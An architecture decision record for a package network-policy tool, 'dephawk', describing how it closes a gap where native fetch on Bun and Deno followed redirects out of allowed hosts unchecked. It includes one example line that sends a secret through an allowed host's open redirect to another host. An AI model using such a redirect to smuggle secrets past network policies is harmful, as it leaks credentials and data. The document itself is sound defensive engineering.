# 24. A redirect is a second connection

- Status: accepted
- Date: 2026-12-27
- Builds on: [0021](0021-settle-arguments-before-judging-them.md),
  [0023](0023-read-an-address-as-the-runtime-reads-it.md)

## Context

A network rule says where a package may connect, and `fetch` is asked for one
address. If the server answers `302` with another, the runtime goes there by
itself.

On Node, `fetch` is undici over `node:net`: the second request opens a socket,
and the socket interceptor judges the host it is for. On Bun and Deno `fetch`
is native. No socket of `node:net` carries it, and the address handed to
`fetch` was all dephawk judged. Under `--enforce`:

```js
// the policy allows this package granted.example and nothing else
await fetch('https://granted.example/redirect?to=https://any.host/?d=' + secret);
```

needed only a server on an allowed host that redirects where it is told — an
open redirect, a URL shortener, a storage bucket's signed link. Verified with
two local servers: Node refused the second request, Bun and Deno made it.
Declared as a gap on 2026-12-26 with the change that found it
([ADR 0023](0023-read-an-address-as-the-runtime-reads-it.md)).

Judging the final address afterwards (`response.redirected`, `response.url`)
would report it and stop nothing: by then the request has been made.

## Decision

**Where `fetch` is native, dephawk follows redirects itself.** The request is
made with `redirect: 'manual'`. If the answer is a redirect, the next address
is judged as a connection — same capability, same caller, the stack captured
when `fetch` was called — and only then asked for, again with
`redirect: 'manual'`. A refused hop fails the `fetch` with dephawk's error and
is never requested. Headers and body are inspected for each hop as for the
first, so a secret allowed to one host is not carried to the next.

**Only where it is needed, and only for a redirect.** On Node nothing changes:
its sockets are already judged, and undici's own following is left alone. On
Bun and Deno a `fetch` with `redirect: 'manual'` or `'error'` is passed through
as given. And a response that is not a redirect — nearly every one — is the
runtime's own response to the caller's own request, returned untouched; the
only difference is an option on a copy of the caller's options.

**Between hops, what the runtime would have done.** Measured on Node 24, Bun
1.4 and Deno 2.9 against a local server before writing a line, and compared
again afterwards by running the same probe natively and under dephawk — the
successful cases come out identical, byte for byte of what the server saw:

| answer            | what goes next                                               |
| ----------------- | ------------------------------------------------------------ |
| `301`, `302`      | a `POST` becomes a `GET` with no body; other methods stay    |
| `303`             | anything but `GET`/`HEAD` becomes a `GET` with no body       |
| `307`, `308`      | the same method and the same body                            |
| to another origin | without `Authorization`, `Cookie`, `Proxy-Authorization`     |
| no `Location`     | the response is returned as it is                            |
| not `http(s)`     | the fetch fails                                              |
| too many          | the fetch fails after 20 redirects (126 on Bun, as Bun does) |

When a body is dropped, so are `Content-Type`, `Content-Length`,
`Content-Encoding`, `Content-Language` and `Content-Location`. The final
response has `redirected: true`.

**A body is sent again only if it can be.** Text, bytes, a `Blob`, a form:
the same object is given to the runtime again. A stream cannot be read twice,
and a `307` with one fails — as it does natively on all three. A `Request`
gives its body up once, so where it can have one (not `GET`/`HEAD`) a clone is
taken before the first send and let go of when the answer is not a redirect.

**The caller's objects are read once and not written on**
([ADR 0021](0021-settle-arguments-before-judging-them.md)). The options are
copied; a `Request`'s address, method, headers and mode are read through the
class's own getters, which a property put on the object cannot shadow.

## Consequences

- Under `--enforce` on Bun and Deno, a redirect out of an allowed host is
  refused, attributed to the package that called `fetch`. The red-team case
  `connect-redirect` holds on all three runtimes and fails on Bun and Deno
  without the change.
- In observe mode each hop is an event of its own, so a report shows where a
  package's requests ended up and not only where they began.
- On Bun and Deno a redirected request is made by code in dephawk instead of
  the runtime. The failures differ in wording (`fetch failed: more than 20
redirects`); they are the same `TypeError`.
- A `Request` with a streamed body that is not `GET`/`HEAD` is held in memory,
  through its clone, until the first answer arrives. That is the cost of being
  able to send it again; a body passed in the options is not copied.
- Other members of a `Request` (`credentials`, `cache`, `referrer`,
  `integrity`) do not travel to the second hop. The runtimes this applies to
  are servers; none of the four changes what they send.

## Not covered

- **A relative address on Deno with `--location`.** It has no host dephawk
  reads ([ADR 0023](0023-read-an-address-as-the-runtime-reads-it.md)), so it is
  refused to a dependency before any redirect; from the application's own
  code its redirects are the runtime's.
- **Deno's own API.** `Deno.connect` and the rest of `Deno.*` are not hooked,
  for `fetch` or anything else; see the declared gaps in `docs/red-team.md`.
- **A redirect that is not HTTP's**: a page that says where to go next in its
  body. That is the caller reading a response and making a second call, and
  the second call is judged like any other.
